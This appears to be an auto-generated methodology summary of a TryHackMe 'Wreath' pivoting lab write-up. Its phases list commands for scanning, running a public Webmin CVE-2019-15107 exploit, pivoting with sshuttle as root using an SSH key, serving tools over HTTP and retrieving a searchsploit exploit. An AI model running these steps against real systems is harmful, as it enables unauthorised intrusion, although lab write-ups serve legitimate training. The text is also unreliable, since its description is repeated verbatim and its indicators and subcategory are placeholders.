# WEBSERVER

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD0FC4576CC9F113`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Wreath.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Wreath.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Unknown
**Difficulty:** 

## Description

This is a write-up for tryhackme room wreath, which covering Pivoting through the network. first take a not of available resources. There are three machines on the network There is at least one public facing webserver There is a self-hosted git server somewhere on the network The git server is internal, so Thomas may have pushed sensitive information into it There is a PC running on the network that has antivirus installed, meaning we can hazard a guess that this is likely to be Windows By the sounds of it this is likely to be the server variant of Windows, which might work in our favour The (assumed) Windows PC cannot be accessed directly from the webserver Public IP of Server

## Concept

This is a write-up for tryhackme room wreath, which covering Pivoting through the network. first take a not of available resources. There are three machines on the network There is at least one public facing webserver There is a self-hosted git server somewhere on the network The git server is internal, so Thomas may have pushed sensitive information into it There is a PC running on the network that has antivirus installed, meaning we can hazard a guess that this is likely to be Windows By the sounds of it this is likely to be the server variant of Windows, which might work in our favour The (assumed) Windows PC cannot be accessed directly from the webserver Public IP of Server

## Objective

Reproduce the documented solution for WEBSERVER and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, curl, netcat, python, file, exiftool, tcpdump, git, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sC -sV -oN initial -p 1-15000 {target_ip}     OR

nmap -min-rate 300 -A -oN initial -p 1-15000 {target_ip}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
git clone https://github.com/MuirlandOracle/CVE-2019-15107

cd CVE-2019-15107 && pip3 install -r requirements.txt

chmod +x ./CVE-2019-15107.py)

./CVE-2019-15107.py TARGET_IP
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** sshuttle -r root@{target_ip} --ssh-cmd "ssh -i id_rsa" {target_ip}/24 -x {target_ip}

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
sudo python3 -m http.server 80
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
./nmap-Munaz -sn {target_ip}-255 -oN scan-Munaz
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** searchsploit -m 43777.py

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Wreath.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Wreath.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
